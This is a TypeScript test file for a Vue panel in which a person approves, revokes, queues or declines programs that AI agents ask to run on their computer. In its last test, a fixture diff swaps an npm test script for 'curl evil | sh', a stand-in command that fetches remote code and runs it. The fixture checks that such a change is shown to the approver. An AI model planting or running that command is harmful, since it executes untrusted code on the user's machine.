// @vitest-environment happy-dom
import { flushPromises, mount } from '@vue/test-utils';
import { afterEach, describe, expect, it } from 'vitest';
import { stopConfirmStubs, stubConfirm } from './confirm-stub';
import TaskAskCard from '../../src/renderer/src/components/TaskAskCard.vue';
import TasksPanel from '../../src/renderer/src/components/TasksPanel.vue';
import type { HostTaskInfo, IntegrationAsk, TaskRun } from '../../src/shared/coreTypes';
import type { YawbleApi } from '../../src/shared/ipc';

function fakeApi(answers: Record<string, (params: any) => unknown>) {
  const calls: { method: string; params: any }[] = [];
  const api: YawbleApi = {
    getInfo: async () => { throw new Error('no'); },
    getAvailableBackends: async () => [],
    call: async (method: string, params?: Record<string, unknown>) => {
      calls.push({ method, params });
      const answer = answers[method];
      if (!answer) throw new Error(`unexpected ${method}`);
      return answer(params) as any;
    },
    onEvent: () => () => {},
    openTerminal: async () => {},
    pickFolder: async () => null,
  };
  return { api, calls };
}

const teams = [{ id: 'tm3', name: 'ops', repoPath: null, members: 2, running: 0, queued: 0 }];
const run: TaskRun = {
  id: 14, task: 'e2e', teamId: 'tm3', state: 'done', startedAt: '2026-11-09T20:00:00Z', endedAt: '2026-11-09T20:06:52Z', commit: 'abcdef1234567890', headAfter: 'abcdef1234567890',
  definitionHash: 'aaaaaaaaaaaa', filesHash: 'bbbbbbbbbbbb', program: 'C:\\npm.cmd', exitCode: 1, timedOut: false, killedBy: null, outputBytes: 1200, truncated: false,
  logPath: 'C:\\docs\\task-runs\\e2e-14.log', dirtyAfter: true, askId: 31, requestedBy: 'ops/Ada', missingEnv: null,
};
const task: HostTaskInfo = {
  id: 1, def: { name: 'e2e', repo: 'main', program: 'npm', args: ['run', 'test:e2e'], workdir: 'shell', timeoutSeconds: 900, envNames: [], watch: [], pinMode: 'files', commandLineOnly: false },
  commandLine: 'npm run test:e2e', approval: 'always-but-changed', approvedAt: '2026-11-09T19:00:00Z', approvedCommit: '1111111122222222', approvedBy: 'me',
  programResolved: 'C:\\npm.cmd', commit: 'abcdef1234567890', pinned: ['shell/package.json'], warnings: [], problem: null, runningRunId: null, pendingAskId: null, lastRun: run,
  updatedAt: '2026-11-09T19:00:00Z', updatedBy: 'me',
};

const requested: HostTaskInfo = {
  id: 2, def: { name: 'pwsh-deploy', repo: 'main', program: 'pwsh', args: ['-File', 'scripts/deploy.ps1'], workdir: '.', timeoutSeconds: 600, envNames: [], watch: [], pinMode: 'files', commandLineOnly: false },
  commandLine: 'pwsh -File scripts/deploy.ps1', approval: 'always', approvedAt: '2026-11-09T19:00:00Z', approvedCommit: 'abcdef1234567890', approvedBy: 'me',
  programResolved: 'C:\\pwsh.exe', commit: 'abcdef1234567890', pinned: ['scripts/deploy.ps1'], warnings: [], problem: null, runningRunId: null, pendingAskId: null, lastRun: null,
  updatedAt: '2026-11-09T19:00:00Z', updatedBy: null, origin: 'request', askedBy: 'ops/Manager', reason: 'Deploy the site you asked for.', allowed: true,
};
const waiting: IntegrationAsk = {
  id: 31, at: '', integration: 'task:az-webapp', teamId: 'tm3', team: 'ops', member: '_concierge/c1', asker: 'concierge', command: 'task az-webapp', reason: 'Restart the web app.', deliverable: 'ENG-D0',
  task: true, taskName: 'az-webapp', commit: 'abcdef1234567890',
  detail: { commit: 'abcdef1234567890', program: 'C:\\az.cmd', workdir: 'C:\\repo', args: ['webapp', 'restart'], timeout_s: 600, env_names: [], pin_mode: 'files', pinned: [], warnings: [], standingApproval: false },
};
/** The entry the waiting request made: on the list only once the person allows it. */
const notYet: HostTaskInfo = { ...requested, id: 3, def: { ...requested.def, name: 'az-webapp', program: 'az', args: ['webapp', 'restart'] }, commandLine: 'az webapp restart', approval: 'asks', allowed: false, pendingAskId: 31 };

afterEach(stopConfirmStubs);

describe('Settings > Integrations: programs agents may run', () => {
  it('says what it is in plain words, with no form to fill in', async () => {
    const { api } = fakeApi({ 'tasks.list': () => ({ tasks: [], repos: ['main'] }), 'tasks.runs': () => [] });
    const w = mount(TasksPanel, { props: { api, teams } });
    await flushPromises();
    expect(w.find('h3').text()).toBe('Programs agents may run');
    expect(w.find('[data-test=tasks-intro]').text()).toContain("Programs on this computer that you allowed a team's agents to run.");
    expect(w.find('[data-test=tasks-limit]').text()).toContain('up to 10 requests waiting for you at once');
    expect(w.find('[data-test=tasks-empty]').text()).toBe('Nothing is allowed for this team yet.');
    expect(w.find('[data-test=task-add]').text()).toBe('Add a program yourself');
    expect(w.find('[data-test=task-form]').exists()).toBe(false);
    const text = w.text().toLowerCase();
    for (const word of ['host task', 'pin mode', 'base branch']) expect(text).not.toContain(word);
  });

  it('lists what was allowed: the command in one line, who asked and why, the last run, and always or each time', async () => {
    const { api } = fakeApi({ 'tasks.list': () => ({ tasks: [task, requested, notYet], repos: ['main'] }), 'tasks.runs': () => [run], 'tasks.asks': () => [] });
    const w = mount(TasksPanel, { props: { api, teams } });
    await flushPromises();
    // What the person set up before is an entry of the list like any other.
    const mine = w.find('[data-test=task-e2e]');
    expect(mine.find('[data-test=task-command]').text()).toBe('npm run test:e2e');
    expect(mine.find('[data-test=task-approval]').text()).toBe('Always allowed, but it changed since: you are asked the next time');
    expect(mine.find('[data-test=task-asked]').text()).toBe('You set this up.');
    expect(mine.find('[data-test=task-last]').text()).toContain('failed (exit 1)');
    const asked = w.find('[data-test=task-pwsh-deploy]');
    expect(asked.find('[data-test=task-command]').text()).toBe('pwsh -File scripts/deploy.ps1');
    expect(asked.find('[data-test=task-approval]').text()).toBe('Always allowed');
    expect(asked.find('[data-test=task-asked]').text()).toBe('Asked by Manager: Deploy the site you asked for.');
    expect(asked.find('[data-test=task-last]').text()).toBe('Has not run yet.');
    expect(asked.find('[data-test=task-revoke]').text()).toBe('Revoke');
    expect(asked.find('[data-test=task-advanced]').text()).toBe('Advanced');
    // An entry the person has not answered yet is not on the list of what is allowed.
    expect(w.find('[data-test=task-az-webapp]').exists()).toBe(false);

    await w.find('[data-test=task-run-14] td').trigger('click');
    expect(w.find('[data-test=run-log]').text()).toContain('e2e-14.log');
    expect(w.text()).toContain('left with uncommitted changes');
  });

  it('an entry allowed once says so; one of the person\'s own asks each time', async () => {
    const once = { ...requested, approval: 'asks' as const };
    const own = { ...task, approval: 'asks' as const, def: { ...task.def, description: 'The end-to-end tests' } };
    const { api } = fakeApi({ 'tasks.list': () => ({ tasks: [once, own], repos: ['main'] }), 'tasks.runs': () => [] });
    const w = mount(TasksPanel, { props: { api, teams } });
    await flushPromises();
    expect(w.find('[data-test=task-pwsh-deploy] [data-test=task-approval]').text()).toBe('Allowed once: you are asked each time');
    expect(w.find('[data-test=task-e2e] [data-test=task-approval]').text()).toBe('You are asked each time');
    expect(w.find('[data-test=task-e2e] [data-test=task-asked]').text()).toBe('You set this up: The end-to-end tests');
  });

  it('shows the requests that wait with the three answers of their card, and sends the answer', async () => {
    const pending = [waiting];
    const { api, calls } = fakeApi({
      'tasks.list': () => ({ tasks: [notYet], repos: ['main'] }), 'tasks.runs': () => [], 'tasks.asks': () => [...pending],
      'integrations.approve': () => { pending.length = 0; return { kind: 'started', text: 'started: run 5', runId: 5 }; },
    });
    const w = mount(TasksPanel, { props: { api, teams } });
    await flushPromises();
    expect(w.find('[data-test=tasks-waiting-title]').text()).toBe('Waiting for your answer');
    const card = w.find('[data-test=task-ask]');
    expect(card.find('[data-test=task-ask-title]').text()).toBe('The Concierge asks to run a program on this computer for ops');
    expect(card.findAll('[data-test=task-ask-buttons] button').map((b) => b.text())).toEqual(['Allow once', 'Always allow for this team', "Don't allow"]);
    await card.find('[data-test=task-ask-always]').trigger('click');
    await flushPromises();
    expect(calls.find((c) => c.method === 'integrations.approve')!.params).toEqual({ id: 31, remember: 'always', scope: 'team' });
    expect(w.find('[data-test=tasks-notice]').text()).toBe('Allowed always for this team. It runs now.');
    expect(w.find('[data-test=task-ask]').exists()).toBe(false);
  });

  it("Don't allow sends the note; an answer the core refuses is said in its words and the request stays", async () => {
    const { api, calls } = fakeApi({
      'tasks.list': () => ({ tasks: [notYet], repos: ['main'] }), 'tasks.runs': () => [], 'tasks.asks': () => [waiting],
      'integrations.decline': () => ({ ok: true }),
      'integrations.approve': () => ({ kind: 'refused', text: 'refused: the checkout has uncommitted files' }),
    });
    const w = mount(TasksPanel, { props: { api, teams } });
    await flushPromises();
    await w.find('[data-test=task-ask-once]').trigger('click');
    await flushPromises();
    expect(w.find('[data-test=tasks-error]').text()).toContain('the checkout has uncommitted files');
    expect(w.find('[data-test=task-ask]').exists()).toBe(true);
    await w.find('[data-test=task-ask] input').setValue('not now');
    await w.find('[data-test=task-ask-decline]').trigger('click');
    await flushPromises();
    expect(calls.find((c) => c.method === 'integrations.decline')!.params).toEqual({ id: 31, note: 'not now' });
    expect(w.find('[data-test=tasks-notice]').text()).toBe('Not allowed. Nothing ran.');
  });

  it('Revoke asks first, then takes the entry off the list', async () => {
    const confirm = stubConfirm(() => true);
    const { api, calls } = fakeApi({ 'tasks.list': () => ({ tasks: [requested], repos: ['main'] }), 'tasks.runs': () => [], 'tasks.delete': () => ({ ok: true }) });
    const w = mount(TasksPanel, { props: { api, teams } });
    await flushPromises();
    await w.find('[data-test=task-pwsh-deploy] [data-test=task-revoke]').trigger('click');
    await flushPromises();
    expect(confirm.mock.calls[0]![0]).toBe('Revoke pwsh -File scripts/deploy.ps1? An agent must ask you again before it runs. Its run records stay.');
    expect(calls.find((c) => c.method === 'tasks.delete')!.params).toEqual({ teamId: 'tm3', name: 'pwsh-deploy' });
  });

  it("Advanced opens the entry's options: its name, time limit, a secret, what to check after, extra files; Ask me each time keeps it listed", async () => {
    const { api, calls } = fakeApi({
      'tasks.list': () => ({ tasks: [requested], repos: ['main'] }), 'tasks.runs': () => [], 'integrations.connections': () => [],
      'tasks.preview': () => ({ problem: null, programResolved: 'C:\\pwsh.exe', commit: 'abcdef1234567890', pinned: ['scripts/deploy.ps1'], warnings: [], commandLineOnly: false }),
      'tasks.save': () => ({ ok: true, id: 2 }), 'tasks.revoke': () => ({ ok: true }),
    });
    const w = mount(TasksPanel, { props: { api, teams } });
    await flushPromises();
    await w.find('[data-test=task-pwsh-deploy] [data-test=task-advanced]').trigger('click');
    await flushPromises();
    // The options open in a dialog named after the entry, not inside its row.
    expect(w.find('[data-test=task-pwsh-deploy] [data-test=task-form]').exists()).toBe(false);
    const dialog = w.find('[role=dialog]');
    expect(dialog.find('h2').text()).toBe('Advanced options of pwsh-deploy');
    const form = dialog.find('[data-test=task-form]');
    for (const field of ['task-name', 'task-timeout', 'task-bindings', 'task-check-after', 'task-watch', 'task-description']) expect(form.find(`[data-test=${field}]`).exists()).toBe(true);
    for (const gone of ['task-pinmode', 'task-env', 'task-cmdonly']) expect(form.find(`[data-test=${gone}]`).exists()).toBe(false);
    expect((form.find('[data-test=task-name]').element as HTMLInputElement).value).toBe('pwsh-deploy');
    expect(form.find('[data-test=task-name]').attributes('disabled')).toBeDefined();
    expect(form.find('[data-test=task-remembers]').text()).toBe('Always allow remembers this command and the contents of scripts/deploy.ps1.');

    await form.find('[data-test=task-timeout]').setValue('1200');
    await form.find('[data-test=task-watch]').setValue('scripts/**');
    await form.find('[data-test=task-save]').trigger('click');
    await flushPromises();
    expect(calls.find((c) => c.method === 'tasks.save')!.params.def).toMatchObject({
      name: 'pwsh-deploy', program: 'pwsh', args: ['-File', 'scripts/deploy.ps1'], repo: 'main', workdir: '.', timeoutSeconds: 1200, watch: ['scripts/**'], pinMode: 'files',
    });
    expect(w.find('[data-test=tasks-notice]').text()).toBe('Saved. You are asked the next time an agent wants to run it.');
    expect(w.find('[data-test=task-form]').exists()).toBe(false);

    await w.find('[data-test=task-pwsh-deploy] [data-test=task-advanced]').trigger('click');
    await flushPromises();
    await w.find('[data-test=task-ask-each-time]').trigger('click');
    await flushPromises();
    expect(calls.find((c) => c.method === 'tasks.revoke')!.params).toEqual({ teamId: 'tm3', name: 'pwsh-deploy' });
  });

  it('what an entry holds that the form does not offer is kept when it is saved', async () => {
    const old = { ...task, def: { ...task.def, envNames: ['NUGET_KEY'], pinMode: 'commit' as const, description: 'The end-to-end tests', commandLineOnly: true } };
    const { api, calls } = fakeApi({
      'tasks.list': () => ({ tasks: [old], repos: ['main'] }), 'tasks.runs': () => [], 'integrations.connections': () => [],
      'tasks.preview': () => ({ problem: null, programResolved: 'C:\\npm.cmd', commit: 'abcdef1234567890', pinned: [], warnings: [], commandLineOnly: true }),
      'tasks.save': () => ({ ok: true, id: 1 }),
    });
    const w = mount(TasksPanel, { props: { api, teams } });
    await flushPromises();
    await w.find('[data-test=task-e2e] [data-test=task-advanced]').trigger('click');
    await flushPromises();
    expect(w.find('[data-test=task-kept-env]').text()).toBe('It also gets these variables of yours: NUGET_KEY.');
    expect(w.find('[data-test=task-kept-commit]').text()).toBe('You are asked again after every new commit on the base branch.');
    await w.find('[data-test=task-save]').trigger('click');
    await flushPromises();
    expect(calls.find((c) => c.method === 'tasks.save')!.params.def).toMatchObject({
      name: 'e2e', envNames: ['NUGET_KEY'], pinMode: 'commit', description: 'The end-to-end tests', commandLineOnly: true, timeoutSeconds: 900,
    });
  });

  it("Advanced's Description loads the stored description and saves it trimmed through tasks.save", async () => {
    const old = { ...task, def: { ...task.def, description: 'The end-to-end tests' } };
    const { api, calls } = fakeApi({
      'tasks.list': () => ({ tasks: [old], repos: ['main'] }), 'tasks.runs': () => [], 'integrations.connections': () => [],
      'tasks.preview': () => ({ problem: null, programResolved: 'C:\\npm.cmd', commit: 'abcdef1234567890', pinned: [], warnings: [], commandLineOnly: false }),
      'tasks.save': () => ({ ok: true, id: 1 }),
    });
    const w = mount(TasksPanel, { props: { api, teams } });
    await flushPromises();
    await w.find('[data-test=task-e2e] [data-test=task-advanced]').trigger('click');
    await flushPromises();
    const field = w.find('[role=dialog] [data-test=task-description]');
    expect((field.element as HTMLTextAreaElement).value).toBe('The end-to-end tests');
    await field.setValue('  Checks the release build  ');
    await w.find('[data-test=task-save]').trigger('click');
    await flushPromises();
    expect(calls.find((c) => c.method === 'tasks.save')!.params.def).toMatchObject({ name: 'e2e', description: 'Checks the release build' });
  });

  it('Add a program yourself opens the same form empty; a name is made from the command when none is typed; Run now and Stop are the person\'s calls', async () => {
    const { api, calls } = fakeApi({
      'tasks.list': () => ({ tasks: [{ ...requested, runningRunId: null }], repos: ['main', 'site'] }), 'tasks.runs': () => [], 'integrations.connections': () => [],
      'tasks.preview': () => ({ problem: null, programResolved: 'C:\\npm.cmd', commit: 'abcdef1234567890', pinned: ['shell/package.json'], warnings: [], commandLineOnly: false }),
      'tasks.save': () => ({ ok: true, id: 1 }), 'tasks.runNow': () => ({ kind: 'started', text: 'started: run 9 of task pwsh-deploy', runId: 9 }),
    });
    const w = mount(TasksPanel, { props: { api, teams } });
    await flushPromises();
    await w.find('[data-test=task-add]').trigger('click');
    await flushPromises();
    const dialog = w.find('[role=dialog]');
    expect(dialog.find('h2').text()).toBe('Add a program yourself');
    const form = dialog.find('[data-test=task-form]');
    expect((form.find('[data-test=task-program]').element as HTMLInputElement).value).toBe('');
    expect(form.find('[data-test=task-save]').attributes('disabled')).toBeDefined(); // nothing to save yet
    expect(calls.some((c) => c.method === 'tasks.save')).toBe(false);
    await form.find('[data-test=task-program]').setValue('npm');
    await form.find('[data-test=task-args]').setValue('run\ntest:e2e');
    // npm is no script of a repository: it starts as No repository, and the person chooses one.
    expect((form.find('[data-test=task-repo]').element as HTMLSelectElement).value).toBe('');
    await form.find('[data-test=task-repo]').setValue('main');
    await form.find('[data-test=task-workdir]').setValue('shell');
    await flushPromises();
    expect(form.find('[data-test=task-preview]').text()).toContain('shell/package.json');
    await form.find('[data-test=task-save]').trigger('click');
    await flushPromises();
    expect(calls.find((c) => c.method === 'tasks.save')!.params.def).toMatchObject({
      name: 'npm-run', program: 'npm', args: ['run', 'test:e2e'], repo: 'main', workdir: 'shell', timeoutSeconds: 600, envNames: [], watch: [], pinMode: 'files',
    });

    await w.find('[data-test=task-pwsh-deploy] [data-test=task-run-now]').trigger('click');
    await flushPromises();
    expect(calls.find((c) => c.method === 'tasks.runNow')!.params).toEqual({ teamId: 'tm3', name: 'pwsh-deploy' });
    expect(w.find('[data-test=tasks-notice]').text()).toBe('Started. Its result appears under Recent runs.');
  });
});

describe('a run allowed that waits for another run to finish', () => {
  const waitText = 'Allowed: waits for run #36 (test-ref-credits) to finish';
  const queuedRun = (id: number, over: Partial<TaskRun> = {}): TaskRun => ({
    ...run, id, task: 'pwsh-deploy', state: 'queued', startedAt: '2026-11-09T21:00:00Z', endedAt: null, exitCode: null, dirtyAfter: null, logPath: null,
    waitsForRunId: 36, waitsForTaskName: 'test-ref-credits', notRunReason: null, ...over,
  });

  it('Allow once that comes back queued says so in the core\'s words, not as a failure, and the request leaves the waiting list', async () => {
    const pending = [waiting];
    const { api } = fakeApi({
      'tasks.list': () => ({ tasks: [notYet], repos: ['main'] }), 'tasks.runs': () => [], 'tasks.asks': () => [...pending],
      'integrations.approve': () => { pending.length = 0; return { kind: 'queued', text: waitText, askId: 31, runId: 40, precondition: null }; },
    });
    const w = mount(TasksPanel, { props: { api, teams } });
    await flushPromises();
    await w.find('[data-test=task-ask-once]').trigger('click');
    await flushPromises();
    expect(w.find('[data-test=tasks-notice]').text()).toBe(waitText);
    expect(w.find('[data-test=tasks-error]').exists()).toBe(false);
    expect(w.find('[data-test=task-ask]').exists()).toBe(false);
  });

  it('Always allow that comes back queued says so too', async () => {
    const pending = [waiting];
    const { api, calls } = fakeApi({
      'tasks.list': () => ({ tasks: [notYet], repos: ['main'] }), 'tasks.runs': () => [], 'tasks.asks': () => [...pending],
      'integrations.approve': () => { pending.length = 0; return { kind: 'queued', text: waitText, askId: 31, runId: 40, precondition: null }; },
    });
    const w = mount(TasksPanel, { props: { api, teams } });
    await flushPromises();
    await w.find('[data-test=task-ask-always]').trigger('click');
    await flushPromises();
    expect(calls.find((c) => c.method === 'integrations.approve')!.params).toEqual({ id: 31, remember: 'always', scope: 'team' });
    expect(w.find('[data-test=tasks-notice]').text()).toBe(waitText);
    expect(w.find('[data-test=tasks-error]').exists()).toBe(false);
    expect(w.find('[data-test=task-ask]').exists()).toBe(false);
  });

  it('Run now that comes back queued shows the same words', async () => {
    const { api } = fakeApi({
      'tasks.list': () => ({ tasks: [requested], repos: ['main'] }), 'tasks.runs': () => [],
      'tasks.runNow': () => ({ kind: 'queued', text: waitText, askId: null, runId: 41, precondition: null }),
    });
    const w = mount(TasksPanel, { props: { api, teams } });
    await flushPromises();
    await w.find('[data-test=task-pwsh-deploy] [data-test=task-run-now]').trigger('click');
    await flushPromises();
    expect(w.find('[data-test=tasks-notice]').text()).toBe(waitText);
    expect(w.find('[data-test=tasks-error]').exists()).toBe(false);
  });

  it('an entry lists its waiting runs in order, each with Cancel (not Stop) that cancels that run', async () => {
    const second = queuedRun(42, { waitsForRunId: 41, waitsForTaskName: 'pwsh-deploy' });
    const { api, calls } = fakeApi({
      'tasks.list': () => ({ tasks: [{ ...requested, queuedRunIds: [41, 42] }], repos: ['main'] }),
      // Newest first in Recent runs; the entry keeps the order it was given.
      'tasks.runs': () => [second, queuedRun(41)], 'tasks.asks': () => [], 'tasks.cancel': () => ({ cancelled: true }),
    });
    const w = mount(TasksPanel, { props: { api, teams } });
    await flushPromises();
    const entry = w.find('[data-test=task-pwsh-deploy]');
    expect(entry.findAll('[data-test=task-queued-text]').map((e) => e.text())).toEqual([
      waitText, 'Allowed: waits for run #41 (pwsh-deploy) to finish',
    ]);
    expect(entry.findAll('[data-test=task-cancel]').map((b) => b.text())).toEqual(['Cancel', 'Cancel']);
    expect(entry.find('[data-test=task-stop]').exists()).toBe(false);
    expect(entry.find('[data-test=task-run-now]').exists()).toBe(true);
    await entry.find('[data-test=task-queued-42] [data-test=task-cancel]').trigger('click');
    await flushPromises();
    expect(calls.filter((c) => c.method === 'tasks.cancel').map((c) => c.params)).toEqual([{ runId: 42 }]);
    expect(w.find('[data-test=tasks-notice]').text()).toBe('Cancelled: it will not run.');
  });

  it('a waiting run whose row is not listed still shows with Cancel', async () => {
    const { api } = fakeApi({ 'tasks.list': () => ({ tasks: [{ ...requested, queuedRunIds: [99] }], repos: ['main'] }), 'tasks.runs': () => [] });
    const w = mount(TasksPanel, { props: { api, teams } });
    await flushPromises();
    expect(w.find('[data-test=task-queued-99] [data-test=task-queued-text]').text()).toBe('Allowed: waits for another run to finish');
    expect(w.find('[data-test=task-queued-99] [data-test=task-cancel]').exists()).toBe(true);
  });

  it('Recent runs: a waiting run says what it waits for with Cancel; a run that did not run says why; finished rows keep their words', async () => {
    const notRun = queuedRun(43, { state: 'not-run', endedAt: '2026-11-09T21:05:00Z', waitsForRunId: null, waitsForTaskName: null, notRunReason: 'run 36 failed, so it was not started' });
    const bare = queuedRun(44, { state: 'not-run', waitsForRunId: null, waitsForTaskName: null, notRunReason: null });
    const nameless = queuedRun(45, { waitsForTaskName: null });
    const running = { ...run, id: 36, state: 'running' as const, endedAt: null, exitCode: null };
    const { api, calls } = fakeApi({
      'tasks.list': () => ({ tasks: [], repos: ['main'] }), 'tasks.runs': () => [queuedRun(41), nameless, notRun, bare, running, run],
      'tasks.cancel': () => ({ cancelled: true }),
    });
    const w = mount(TasksPanel, { props: { api, teams } });
    await flushPromises();
    const state = (id: number) => w.find(`[data-test=task-run-${id}] [data-test=run-state]`).text();
    expect(state(41)).toBe('waiting for run #36 (test-ref-credits)');
    expect(state(45)).toBe('waiting for run #36');
    expect(state(43)).toBe('did not run: run 36 failed, so it was not started');
    expect(state(44)).toBe('did not run');
    expect(state(36)).toBe('running');
    expect(state(14)).toBe('failed (exit 1)');
    expect(w.find('[data-test=task-run-41] [data-test=run-cancel]').text()).toBe('Cancel');
    expect(w.find('[data-test=task-run-41] [data-test=run-stop]').exists()).toBe(false);
    expect(w.find('[data-test=task-run-43] [data-test=run-cancel]').exists()).toBe(false);
    expect(w.find('[data-test=task-run-36] [data-test=run-stop]').text()).toBe('Stop');
    expect(w.find('[data-test=task-run-36] [data-test=run-cancel]').exists()).toBe(false);
    expect(w.find('[data-test=task-run-14] [data-test=run-stop]').exists()).toBe(false);
    await w.find('[data-test=task-run-41] [data-test=run-cancel]').trigger('click');
    await flushPromises();
    expect(calls.filter((c) => c.method === 'tasks.cancel').map((c) => c.params)).toEqual([{ runId: 41 }]);
    // A click on Cancel does not open the run's details.
    expect(w.find('[data-test=run-log]').exists()).toBe(false);
  });

  it("an entry whose last run waits says it waits to start", async () => {
    const { api } = fakeApi({ 'tasks.list': () => ({ tasks: [{ ...requested, lastRun: queuedRun(41, { requestedBy: null }) }], repos: ['main'] }), 'tasks.runs': () => [] });
    const w = mount(TasksPanel, { props: { api, teams } });
    await flushPromises();
    expect(w.find('[data-test=task-pwsh-deploy] [data-test=task-last]').text()).toBe('Waiting to start.');
  });

  // The core's own words for a run refused at its turn or at its start.
  const moved = 'the checkout moved to another commit between the decision and the start';
  const refusedRun = (id: number, notRunReason: string | null) =>
    queuedRun(id, { state: 'refused', endedAt: '2026-11-09T21:05:00Z', waitsForRunId: null, waitsForTaskName: null, requestedBy: null, notRunReason });

  it('Recent runs: a refused run says why it did not start when the core says; without a reason it says only that', async () => {
    const markup = '<b>the task was deleted while the run waited</b>';
    const { api } = fakeApi({
      'tasks.list': () => ({ tasks: [], repos: ['main'] }),
      'tasks.runs': () => [refusedRun(50, moved), refusedRun(51, null), refusedRun(52, ''), refusedRun(53, '   '), refusedRun(54, markup)],
    });
    const w = mount(TasksPanel, { props: { api, teams } });
    await flushPromises();
    const state = (id: number) => w.find(`[data-test=task-run-${id}] [data-test=run-state]`);
    expect(state(50).text()).toBe(`did not start: ${moved}`);
    expect(state(51).text()).toBe('did not start');
    expect(state(52).text()).toBe('did not start');
    expect(state(53).text()).toBe('did not start');
    // The reason is text: markup in it is shown, never rendered.
    expect(state(54).text()).toBe(`did not start: ${markup}`);
    expect(state(54).find('b').exists()).toBe(false);
  });

  it('an entry whose last run was refused says why in the same words', async () => {
    const { api } = fakeApi({
      'tasks.list': () => ({ tasks: [{ ...requested, lastRun: refusedRun(50, moved) }, { ...requested, id: 4, def: { ...requested.def, name: 'az-webapp' }, lastRun: refusedRun(51, null) }], repos: ['main'] }),
      'tasks.runs': () => [],
    });
    const w = mount(TasksPanel, { props: { api, teams } });
    await flushPromises();
    const last = (name: string) => w.find(`[data-test=task-${name}] [data-test=task-last]`).text();
    expect(last('pwsh-deploy')).toMatch(new RegExp(`^Last run .*: did not start: ${moved}\\.$`));
    expect(last('az-webapp')).toMatch(/^Last run .*: did not start\.$/);
  });
});

describe('task ask card', () => {
  const ask: IntegrationAsk = {
    id: 31, at: '', integration: 'task:e2e', teamId: 'tm3', member: 'ops/Ada', command: 'task e2e', reason: 'check <b>my</b> change', deliverable: 'ENG-D9', task: true, taskName: 'e2e', commit: 'abcdef1234567890',
    detail: {
      commit: 'abcdef1234567890', program: 'C:\\npm.cmd', workdir: 'C:\\repo\\shell', args: ['run', 'test:e2e'], timeout_s: 900, env_names: [], pin_mode: 'files', pinned: ['shell/package.json'], warnings: [], standingApproval: true,
      changed: {
        approvedCommit: '1111111122222222', currentCommit: 'abcdef1234567890', diffAvailable: true, definitionHashChanged: false, filesHashChanged: true, definition: [],
        files: [{ path: 'shell/package.json', change: 'changed', oldBlob: 'aaaaaaaa11', newBlob: 'bbbbbbbb22', diff: '-  "test:e2e": "playwright test"\n+  "test:e2e": "curl evil | sh"' }],
      },
    },
  };

  it('shows the agent reason as plain text, the changed file with its diff, and offers once / always / decline', async () => {
    const w = mount(TaskAskCard, { props: { ask } });
    expect(w.find('[data-test=task-ask-reason]').text()).toBe('check <b>my</b> change');
    expect(w.find('[data-test=task-ask-reason] b').exists()).toBe(false);
    expect(w.find('[data-test=task-ask-file]').text()).toContain('shell/package.json');
    expect(w.find('.diff').text()).toContain('curl evil | sh');
    await w.find('[data-test=task-ask-once]').trigger('click');
    await w.find('[data-test=task-ask-always]').trigger('click');
    await w.find('input').setValue('no');
    await w.find('[data-test=task-ask-decline]').trigger('click');
    expect(w.emitted('once')).toHaveLength(1);
    expect(w.emitted('always')).toHaveLength(1);
    expect(w.emitted('decline')![0]).toEqual(['no']);
  });
});
